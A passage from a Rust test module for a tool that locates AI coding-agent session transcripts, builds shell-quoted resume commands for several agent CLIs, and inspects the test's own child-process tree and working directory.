            RootsEnv::default().for_session(&serde_json::json!({}), home2.path(), None, None);
        let config_root = home2.path().join(".config").join("claude").join("projects");
        assert!(roots2.claude_dirs().any(|d| d == config_root), "{roots2:?}");
        std::fs::write(
            project_dir(&default_claude_root(home2.path()), cwd).join("a.jsonl"),
            b"{}",
        )
        .unwrap();
        std::fs::write(project_dir(&config_root, cwd).join("b.jsonl"), b"{}").unwrap();
        assert_eq!(
            claude_transcript_in_window(&roots2, cwd, SystemTime::now(), &HashSet::new()),
            None,
            "one candidate per root is still two candidates"
        );
    }

    #[test]
    fn resume_commands_match_each_provider_and_quote_their_inputs() {
        assert_eq!(
            resume_command("claude", "abc-123", None).as_deref(),
            Some("claude --resume 'abc-123'")
        );
        assert_eq!(
            resume_command("codex", "abc", Some("/tmp/x")).as_deref(),
            Some("cd '/tmp/x' && codex resume 'abc'")
        );
        assert_eq!(
            resume_command("agy", "abc", None).as_deref(),
            Some("agy --conversation 'abc'")
        );
        assert_eq!(resume_command("shell", "abc", None), None);
        // A directory with a quote in it can't break out of the command.
        assert_eq!(
            resume_command("claude", "id", Some("/tmp/it's")).as_deref(),
            Some(r"cd '/tmp/it'\''s' && claude --resume 'id'")
        );
    }

    #[test]
    fn process_index_finds_oldest_nested_agent() {
        let now = SystemTime::UNIX_EPOCH + std::time::Duration::from_secs(100);
        let table = vec![
            ProcInfo {
                pid: 10,
                ppid: 1,
                started: now,
                args: "/bin/zsh".into(),
            },
            ProcInfo {
                pid: 20,
                ppid: 10,
                started: now + std::time::Duration::from_secs(10),
                args: "/bin/sh -c sub".into(),
            },
            ProcInfo {
                pid: 30,
                ppid: 20,
                started: now + std::time::Duration::from_secs(20),
                args: "codex --model gpt-5".into(),
            },
            ProcInfo {
                pid: 40,
                ppid: 10,
                started: now + std::time::Duration::from_secs(15),
                args: "claude --resume abc".into(),
            },
        ];
        let idx = ProcessIndex::new(&table);
        let (found, provider) = idx.find_nested_agent(10).expect("nested agent found");
        assert_eq!(found.pid, 40);
        assert_eq!(provider, "claude");
        assert!(idx.find_nested_agent(999).is_none());
    }

    #[test]
    #[allow(clippy::disallowed_methods)] // test: spawns a controlled child to verify native libproc/sysctl tree + cwd
    fn perf_guard_nested_macos_process_tree_and_cwd_zero_spawns() {
        // Verify KERN_PROCARGS2 binary framing parser on all platforms.
        let mut raw = Vec::new();
        raw.extend_from_slice(&3i32.to_ne_bytes());
        raw.extend_from_slice(b"/opt/homebrew/bin/claude\0\0\0");
        raw.extend_from_slice(b"claude\0--resume\0abc-123\0HOME=/tmp\0");
        assert_eq!(
            parse_kern_procargs2(&raw).as_deref(),
            Some("claude --resume abc-123")
        );
        assert_eq!(parse_kern_procargs2(&[0, 0]), None);

        // Empty root set returns immediately with 0 rows.
        assert!(process_table_for_roots(&[]).is_empty());

        let td = tempfile::tempdir().unwrap();
        let expected_cwd = std::fs::canonicalize(td.path()).unwrap();
        let mut child = std::process::Command::new("/bin/sleep")
            .arg("5")
            .current_dir(&expected_cwd)
            .spawn()
            .expect("spawn sleep");
        let child_pid = child.id();

        let me = std::process::id();
        let rows = process_table_for_roots(&[me]);
        let found = rows
            .iter()
            .find(|r| r.pid == child_pid)
            .expect("process_table_for_roots must include spawned child");
        assert_eq!(found.ppid, me);
        assert!(
            found.args.contains("sleep") && found.args.contains("5"),
            "expected sleep argv, got {:?}",
            found.args
        );
        #[cfg(target_os = "macos")]
        {
            // Must walk only descendants of `roots`, never the whole 1,000-PID system table.
            assert!(
                !rows.iter().any(|r| r.pid == 1),
                "process_table_for_roots must not include unrelated PID 1"
            );
            assert!(
                rows.len() <= 32,
                "expected only descendants of this test process, got {} rows",
                rows.len()
            );
        }

        let got_cwd = process_cwd(child_pid).expect("process_cwd for live child");
        let got_canon = std::fs::canonicalize(&got_cwd).unwrap_or_else(|_| got_cwd.into());
        assert_eq!(got_canon, expected_cwd);

        let _ = child.kill();
        let _ = child.wait();
    }
}
